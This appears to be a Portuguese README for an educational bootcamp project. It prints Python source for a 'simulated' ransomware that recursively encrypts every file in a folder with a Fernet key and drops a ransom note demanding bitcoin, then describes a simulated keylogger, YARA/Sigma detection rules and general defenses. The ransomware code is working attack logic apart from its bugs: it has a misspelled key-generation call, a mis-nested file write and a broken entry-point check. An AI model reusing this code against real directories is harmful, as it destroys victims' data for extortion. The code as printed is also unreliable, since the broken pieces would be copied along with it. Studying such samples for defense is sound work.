# Desafio-DIO
Este repositório apresenta a implementação e documentação de um ransomware simulado e um keylogger simulado desenvolvidos em Python, com propósito exclusivamente educacional. O projeto foi criado em ambiente controlado para estudo do comportamento de malwares e das práticas de mitigação e defesa em Segurança da Informação.
CODIGO PYTHON UTILIZADO 
 from cryptography.fernet import Fernet
import os

#1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.gerate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb"). read()

#3. Criptografar um unico arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo,"rb") as file:
        dados = file.read()
        dados_encriptados = f.encrypt(dados)
        with open(arquivo, "wb") as file:
            file.write(dados_encriptados)

#4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista= []        
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

#5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
      f.write("Seus arquivos foram criptografados!\n")  
      f.write("Envia 1 bitcoin para o endereço X e envie o comprovante!\n")
      f.write("Depois disso, enviaremos a chave para voce recuperar seus dados")

#6 Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografados!")

    if __name__=="_main_":
        main()


O projeto foi desenvolvido com o objetivo de simular, em ambiente controlado, o funcionamento básico de dois tipos comuns de malware: ransomware e keylogger. Todo o processo foi conduzido de forma segura, utilizando pastas específicas para testes e garantindo que nenhum arquivo real do sistema fosse afetado.

🔐 Ransomware Simulado

A implementação do ransomware seguiu um fluxo organizado em etapas.
Primeiro, foi gerada uma chave criptográfica utilizando o módulo Fernet, responsável por realizar a criptografia simétrica dos arquivos. Essa chave foi armazenada em um arquivo próprio, permitindo que o processo pudesse carregar e reutilizar a chave posteriormente.

Em seguida, foi implementada a função responsável por identificar os arquivos que seriam criptografados. Para isso, o programa percorre, de forma recursiva, a pasta definida para testes e coleta todos os arquivos encontrados, exceto o próprio script e os arquivos de chave. Essa etapa garante que apenas o ambiente de teste seja modificado.

Após identificar os arquivos, cada um deles é aberto, lido e criptografado com a chave gerada anteriormente. Os dados originais são substituídos pela versão criptografada, simulando o comportamento real de um ransomware que “sequestra” dados da vítima.

Para completar a simulação, é gerado automaticamente um arquivo chamado “LEIA ISSO.txt”, contendo uma mensagem de resgate. Esse arquivo representa a fase final do ataque, na qual o usuário é informado de que seus arquivos foram criptografados e instruído a realizar um suposto pagamento.

Por fim, o script exibe uma mensagem informando que o processo foi concluído com sucesso.

🎹 Keylogger Simulado

O keylogger simulado foi desenvolvido com o propósito de demonstrar como esse tipo de software registra ações do usuário. Em vez de capturar teclas reais — algo que seria inadequado em ambientes não controlados —, foi criada uma simulação segura.

O script gera uma sequência de entradas que imitam teclas comuns, como letras, números e comandos especiais. Esses eventos simulados são registrados em um arquivo de log, com marcação de horário para cada entrada. Dessa forma, o arquivo final representa como um keylogger real armazenaria informações capturadas do teclado.

🛡️ Detecção e Defesa

Além das simulações, o projeto inclui arquivos de detecção nos formatos YARA e Sigma, utilizados em ferramentas de segurança para identificar comportamentos suspeitos. Essas regras foram criadas com base em padrões presentes nos próprios scripts, como nomes de arquivos e características de execução.

Por fim, o projeto também aborda estratégias essenciais de mitigação e defesa, incluindo uso de antivírus, firewall, sandboxing e conscientização do usuário. Tais práticas reforçam a importância de compreender ataques para saber preveni-los.

